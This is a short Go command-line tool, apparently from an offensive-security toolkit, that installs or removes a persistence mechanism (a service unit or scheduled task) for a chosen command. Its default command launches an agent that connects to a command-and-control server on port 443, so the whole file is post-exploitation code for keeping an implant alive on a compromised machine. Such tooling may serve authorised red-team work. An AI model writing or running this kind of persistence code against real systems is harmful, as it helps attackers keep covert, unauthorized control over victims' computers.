package main

import (
	"flag"
	"fmt"
	"os"

	"github.com/Autumn-27/artex/arsenal/persist"
)

func main() {
	op := flag.String("op", "install", "install | uninstall")
	name := flag.String("name", "[NAME]", "unit or task name")
	command := flag.String("command", "[PATH]/agent --c2 [TARGET_IP]:443", "command to persist")
	flag.Parse()
	cfg := persist.Config{Name: *name, Command: *command}
	var err error
	if *op == "uninstall" {
		err = persist.Uninstall(cfg)
	} else {
		err = persist.Install(cfg)
	}
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	fmt.Println("ok", *op, *name)
}
